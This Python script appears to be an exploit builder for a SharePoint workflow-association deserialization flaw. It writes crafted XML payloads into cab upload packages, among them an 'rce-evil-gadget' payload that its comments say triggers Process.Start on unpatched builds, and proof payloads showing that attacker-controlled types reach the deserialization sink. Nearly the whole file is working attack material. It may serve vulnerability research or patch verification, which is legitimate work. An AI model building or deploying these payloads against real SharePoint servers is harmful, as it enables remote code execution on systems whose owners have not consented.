from pathlib import Path
import shutil
import subprocess
import textwrap

BASE = Path(__file__).resolve().parent
DEBUG = BASE / "bin" / "Debug"
SRC = DEBUG / "cab"
OUTROOT = DEBUG / "payloads"

SPWFA_TYPE = "Microsoft.SharePoint.Workflow.SPWorkflowAssociation, Microsoft.SharePoint, Version=16.0.0.0, Culture=neutral, PublicKeyToken=71e9bce111e9429c"
SORTEDSET_INT = "System.Collections.Generic.SortedSet`1[[System.Int32, mscorlib, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089]], System, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089"
STRINGCOLLECTION = "System.Collections.Specialized.StringCollection, System, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089"
JARRAY = "Newtonsoft.Json.Linq.JArray, Newtonsoft.Json, Version=6.0.0.0, Culture=neutral, PublicKeyToken=30ad4fe6b2a6aeed"

PAYLOADS = {
    # Plain scalar reference payload (3 [Persisted] fields). Sink runs DeserializeBasicObject
    # but all types are scalar (String/Guid/Int32) -> no InvokeEmptyConstructor. Use to confirm
    # the cab parses end-to-end through UploadPackages without triggering collection branches.
    "sample-3fld": f'''<?xml version="1.0" encoding="utf-8"?>
<WorkflowAssociations>
  <WorkflowAssociation>
    <object type="{SPWFA_TYPE}">
      <fld name="m_strName" type="String">My Workflow</fld>
      <fld name="m_baseId" type="Guid">c6968bff-af45-4c5f-8f23-b06f67a4a3dc</fld>
      <fld name="m_configuration" type="Int32">0</fld>
    </object>
  </WorkflowAssociation>
</WorkflowAssociations>
''',
    # Evil.Gadget RCE gadget. Evil.dll (strong-named, token 59e22c2173839606) must be dropped
    # into a CLR-probing folder (sp0180\bin / 16\ISAPI / GAC) on the server. The empty ctor
    # runs Process.Start on construction via the IList branch (unpatched build only).
    "rce-evil-gadget": f'''<?xml version="1.0" encoding="utf-8"?>
<WorkflowAssociations>
  <WorkflowAssociation>
    <object type="{SPWFA_TYPE}">
      <fld name="m_strName" type="Evil.Gadget, Evil, Version=1.0.0.0, Culture=neutral, PublicKeyToken=59e22c2173839606">
        <sFld type="String">trigger</sFld>
      </fld>
    </object>
  </WorkflowAssociation>
</WorkflowAssociations>
''',
    "safe-sortedset-int": f'''<?xml version="1.0" encoding="utf-8"?>
<WorkflowAssociations>
  <WorkflowAssociation>
    <object type="{SPWFA_TYPE}">
      <fld name="m_updatedProp" type="{SORTEDSET_INT}">
        <sFld type="Int32">9</sFld>
        <sFld type="Int32">3</sFld>
        <sFld type="Int32">7</sFld>
      </fld>
    </object>
  </WorkflowAssociation>
</WorkflowAssociations>
''',
    # Non-allowlisted IList in KB5002870. On KB5002854, DeserializeBasicObject should call
    # new StringCollection(); ((IList)collection).Add("alpha"); Add("beta") before type mismatch discard.
    "blocked-stringcollection-ilist": f'''<?xml version="1.0" encoding="utf-8"?>
<WorkflowAssociations>
  <WorkflowAssociation>
    <object type="{SPWFA_TYPE}">
      <fld name="m_strName" type="{STRINGCOLLECTION}">
        <sFld type="String">alpha</sFld>
        <sFld type="String">beta</sFld>
      </fld>
    </object>
  </WorkflowAssociation>
</WorkflowAssociations>
''',
    # Optional JSON.NET candidate; may fail if exact assembly version is absent. Useful when Newtonsoft.Json is loaded.
    "blocked-jarray-ilist": f'''<?xml version="1.0" encoding="utf-8"?>
<WorkflowAssociations>
  <WorkflowAssociation>
    <object type="{SPWFA_TYPE}">
      <fld name="m_strName" type="{JARRAY}">
        <sFld type="String">alpha</sFld>
        <sFld type="Int32">123</sFld>
      </fld>
    </object>
  </WorkflowAssociation>
</WorkflowAssociations>
''',
    # PROOF: a non-existent attacker-controlled type. If the sink (InvokeEmptyConstructor /
    # DeserializeBasicObject) tries to instantiate it, the server throws a type-load error whose
    # message contains our marker string SINK_PROOF_TYPELOAD_MARKER. This proves the sink reaches
    # an attacker-controlled type without any term-store / IList restriction on this unpatched build.
    "proof-typeload-marker": f'''<?xml version="1.0" encoding="utf-8"?>
<WorkflowAssociations>
  <WorkflowAssociation>
    <object type="{SPWFA_TYPE}">
      <fld name="m_updatedProp" type="AttackerControlled.SINK_PROOF_TYPELOAD_MARKER.DoesNotExistMarker, Evil, Version=1.0.0.0, Culture=neutral, PublicKeyToken=deadbeefdeadbeef">
        <sFld type="String">x</sFld>
      </fld>
    </object>
  </WorkflowAssociation>
</WorkflowAssociations>
''',
    # PROOF 2: unpatched IList branch. StringCollection (a real, existing IList in System.dll) is
    # instantiated via InvokeEmptyConstructor AND each child element is recursed through
    # DeserializeBasicObject. We make the child a non-existent attacker type to get the ULS marker,
    # proving the IList was instantiated and .Add() was about to run on a recursed attacker type.
    # On the PATCHED build KB5002870, StringCollection is rejected by ValidateIListType before this.
    "proof-ilist-stringcollection": f'''<?xml version="1.0" encoding="utf-8"?>
<WorkflowAssociations>
  <WorkflowAssociation>
    <object type="{SPWFA_TYPE}">
      <fld name="m_updatedProp" type="{STRINGCOLLECTION}">
        <sFld type="AttackerControlled.SINK_PROOF_ILIST_CHILD_MARKER.NoType, Evil2, Version=1.0.0.0, Culture=neutral, PublicKeyToken=cafebabecafebabe">x</sFld>
      </fld>
    </object>
  </WorkflowAssociation>
</WorkflowAssociations>
''',
}

DDF_TEMPLATE = '''.OPTION EXPLICIT
.Set CabinetNameTemplate={cab_name}
.Set DiskDirectoryTemplate={disk_dir}
.Set Cabinet=on
.Set Compress=on
.Set CompressionType=MSZIP
.Set UniqueFiles=off
.Set RptFileName=NUL
.Set InfFileName=NUL
"ExportSettings.xml"
"Manifest.xml"
"manifest1.xml"
"Requirements.xml"
"RootObjectMap.xml"
"SystemData.xml"
"UserGroup.xml"
"workflowassociation.xml"
'''

def make_payload(name: str, xml: str) -> Path:
    work = OUTROOT / name / "cab"
    if work.parent.exists():
        shutil.rmtree(work.parent)
    work.mkdir(parents=True)
    for f in SRC.glob("*.xml"):
        shutil.copy2(f, work / f.name)
    (work / "workflowassociation.xml").write_text(xml, encoding="utf-8")
    ddf = work / "payload.ddf"
    cab_name = f"{name}.cab"
    ddf.write_text(DDF_TEMPLATE.format(cab_name=cab_name, disk_dir=str(work.parent)), encoding="utf-8")
    subprocess.check_call(["makecab.exe", "/F", str(ddf)], cwd=str(work))
    return work.parent / cab_name

if __name__ == "__main__":
    OUTROOT.mkdir(parents=True, exist_ok=True)
    for name, xml in PAYLOADS.items():
        out = make_payload(name, xml)
        print(out)
